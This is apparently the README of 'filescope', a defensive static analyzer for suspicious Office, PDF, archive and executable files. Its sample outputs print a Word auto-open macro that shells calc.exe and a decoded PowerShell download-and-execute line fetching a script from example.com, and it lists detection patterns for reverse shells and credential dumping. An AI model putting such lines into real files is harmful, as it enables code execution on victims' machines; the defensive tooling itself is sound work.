<div align="center">

# filescope

**Static analysis of suspicious files: what the file is, what is hidden inside it, and whether it looks malicious. Nothing in the file is ever executed.**

Office macros, PDF JavaScript, archive bombs, encoded PowerShell, packed executables, all in
one pass, with every parser written from scratch for hostile input.

[![CI](https://github.com/aitanibadova-commits/filescope/actions/workflows/ci.yml/badge.svg)](https://github.com/aitanibadova-commits/filescope/actions/workflows/ci.yml)
![C++20](https://img.shields.io/badge/C%2B%2B-20-00599C?logo=cplusplus)
![dependencies](https://img.shields.io/badge/dependencies-none-success)
![license](https://img.shields.io/badge/license-MIT-blue)

<img src="docs/demo.gif" width="820" alt="filescope unpacking a ZIP with an encoded PowerShell command">

</div>

---

## Example: a macro-enabled Word document

```console
$ filescope --code invoice.docm
invoice.docm
  type     Word document (OOXML), macro-enabled
  size     1.4 KiB, entropy 7.30
  sha256   d950ed28d5525384e8b2ce01f7ae2e4ad0c6d119266b382a4c0b49a982f3f500

verdict: likely malicious (score 82/100)

findings:
  info   macro project present (vbaProject.bin)
  medium document contains VBA macros  [word/vbaProject.bin]
  high   macro runs automatically when the document opens: autoopen  [word/vbaProject.bin > VBA module ThisDocument]
  high   macro starts processes  [word/vbaProject.bin > VBA module ThisDocument]

structure:
  invoice.docm (Word document (OOXML), macro-enabled, 1.4 KiB, entropy 7.30)
  └─ word/vbaProject.bin (OLE2 compound file, 3.5 KiB, entropy 2.32)
     └─ VBA module ThisDocument (VBA macro source, 240 B, entropy 4.81)

----- invoice.docm > word/vbaProject.bin > VBA module ThisDocument (VBA macro source) -----
Attribute VB_Name = "ThisDocument"
Sub AutoOpen()
    Dim app As String
    app = Chr(99) & Chr(97) & Chr(108) & Chr(99) & ".exe"
    Shell app, vbNormalFocus
End Sub
```

To get there, filescope reads the ZIP container with its own DEFLATE decoder, then parses the
OLE2 compound file inside it. It follows the VBA project's `dir` stream to the module and
decompresses the macro source with its own MS-OVBA implementation.

## Example: a PDF with three layers

```console
$ filescope update.pdf
verdict: likely malicious (score 100/100)

findings:
  medium names obfuscated with #xx escapes (e.g. /J#61vaScript)
  high   JavaScript that runs automatically (OpenAction / AA)
  medium embedded files
  medium dynamically built or decoded script (eval / unescape / fromCharCode)  [JavaScript in object 5]
  high   PowerShell with an encoded command line: IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')  [embedded file (object 8)]
  high   downloads code from the network and executes it  [embedded file (object 8) > decoded -EncodedCommand]

indicators:
  url       http://phish.example.com/login
  url       http://example.com/a.ps1

structure:
  update.pdf (PDF document, 1.2 KiB, entropy 5.97)
  ├─ JavaScript in object 5 (PDF JavaScript, 60 B, entropy 4.35)
  └─ embedded file (object 8) (PowerShell code, 279 B, entropy 4.88)
     └─ decoded -EncodedCommand (PowerShell code (decoded), 73 B, entropy 4.93)
```

filescope peels the layers in order:

1. It decodes the FlateDecode streams.
2. It undoes the `#xx` name obfuscation, which hides `/JavaScript` from naive scanners.
3. It extracts the embedded file.
4. It finds the `-EncodedCommand` in it, decodes the base64 UTF-16 payload, and analyzes that as
   a new object.

## What it understands

| Format | What is extracted and checked |
|---|---|
| **ZIP**, OOXML (docx/xlsx/pptx), JAR, APK | ZIP64 and entry extraction. Bomb checks: declared vs real size, compression ratio, overlapping entries. Zip slip (`../`), absolute paths, encrypted entries, executable file types inside. For Office: VBA projects, **remote template injection**, external OLE links (the MSDT "Follina" pattern), DDE fields. |
| **OLE2 / CFB** (doc/xls/ppt/msg) | FAT/DIFAT/mini-stream chains with cycle detection. VBA projects: `dir` stream, module streams, **macro source**. Auto-exec macros and dangerous calls (Shell, downloads, Win32 API, WMI), obfuscation, **Excel 4.0 macro sheets** and very hidden sheets, embedded `Ole10Native` packages, Equation Editor objects (CVE-2017-11882), password-encrypted documents. |
| **PDF** | Objects and streams, FlateDecode / ASCIIHex / ASCII85, object streams, `#xx` name escapes. Auto-run JavaScript, Launch actions, JavaScript extracted from strings or streams, known exploit APIs, heap-spray patterns. **Embedded files are extracted and analyzed.** Also URIs, polyglot headers and incremental updates. |
| **RTF** | `\objdata` objects decoded (OLE 1.0 header → OLE2 payload), `\objupdate`, Equation Editor and package objects |
| **PE** | Headers, compile time, sections with entropy and W+X, packer section names, the entry point outside code, the import table (PE32 and PE32+), run-time API resolution, TLS callbacks, overlay, signature and .NET presence |
| **ELF** | Type, machine, interpreter, W+X segments, executable stack, missing sections, UPX, entropy |
| **gzip** | Decompressed with bomb limits, then analyzed |
| **Scripts and text** | Language detection (PowerShell, VBScript, JavaScript, batch, shell, Python). Download-and-execute, reverse shells, `certutil` abuse, Defender tampering, shadow-copy deletion, persistence, encoded commands (decoded), embedded base64 files (decoded) |
| **Any binary** | MD5 / SHA-1 / SHA-256, entropy. Strings in ASCII and UTF-16LE, mined for URLs, IPv4 addresses (ignoring version numbers), e-mails, registry keys, paths and command lines. API groups: process injection, keylogging, credential dumping, ransomware commands, mining pools. |

The results form a tree. Every extracted object is analyzed like a top-level file, up to a
nesting limit. Findings are graded `info` / `low` / `medium` / `high`, and these add up to a
score from 0 to 100:

| Score | Verdict | Exit status |
|---|---|---|
| below 20 | **no known-bad indicators** | 0 |
| 20 to 59 | **suspicious** | 1 |
| 60 and above | **likely malicious** | 2 |

Because of the exit status, filescope can gate a mail or upload pipeline. `--json` produces
the full tree for other tools.

## Built for hostile input

- **Bounds-checked parsing.** Every parser reads through one reader that checks bounds. A
  malformed file becomes a `low` finding, never a crash.
- **Bombs are measured, not obeyed.** Decompression stops at an output limit. Each object and the
  total extracted size are capped (`--max-size`), and so is the nesting depth (`--max-depth`).
- **No infinite loops.** OLE sector chains are checked for cycles, and directory trees and record
  loops are bounded.
- **Fuzzed.** CI runs this under ASan and UBSan with GCC and clang:
  - 2,700 mutated versions of the fixtures: bit flips, truncation, splices;
  - random data behind every supported magic number.

## Correctness

| Component | Verified against |
|---|---|
| MD5, SHA-1, SHA-256 | RFC 1321 / FIPS 180 test vectors, including one million "a", and odd-sized streaming. Also coreutils `md5sum`/`sha1sum`/`sha256sum` on real binaries. |
| DEFLATE | 300 fixed vectors from zlib (every level, every strategy, including stored, fixed-Huffman and RLE). Plus 400 random inputs compressed **live by zlib** with random levels, strategies and memory levels in every test run. |
| MS-OVBA | Round trip through a reference compressor (`tools/make_fixtures.py`) whose output **oletools/olevba** also decodes |
| Formats | Fixtures generated from scratch. The OLE2 files open in `olefile` and their macros are extracted by `olevba`, so the samples follow the real formats and not just this parser. |

The fixtures are deliberately harmless. They contain the structures that matter (an auto-run
macro, PDF actions, a 20 MiB zip bomb, traversal names, an Equation Editor object, an
injection-style import table), but the payloads only start `calc.exe` or point at
`example.com`.

## Download

Each [release](https://github.com/aitanibadova-commits/filescope/releases) has prebuilt static
binaries, so no compiler or runtime is needed:

- **Linux x86-64:** `filescope-<version>-linux-x86_64.tar.gz`
- **Windows x86-64:** `filescope-<version>-windows-x86_64.zip`

Both are built by [a workflow](.github/workflows/release.yml) from the tagged source; a version bump in `CMakeLists.txt` publishes a new release. The Windows
binary is smoke-tested on a Windows runner before it is attached. Compare each download with
`SHA256SUMS`.

## Build

```sh
cmake -S . -B build && cmake --build build -j
./build/filescope-tests
./build/filescope suspicious.docm
python3 tools/make_fixtures.py      # regenerate the test samples
```

There are no runtime dependencies. If zlib is installed, the tests use it as a live reference.

## Limitations

- Static analysis judges what code *could* do, not what it *does*. Heavily obfuscated macros or
  scripts can hide their intent from pattern rules.
- Not unpacked or decoded:
  - RAR and 7z archives (detected, not unpacked);
  - LZW and image filters in PDFs;
  - encrypted PDFs (detected, not decrypted).
- Excel 4.0 macros are detected through the sheet type in BIFF8 workbooks. Their formulas are
  not decompiled.
- Signatures are reported as present, not cryptographically verified.

## License

MIT
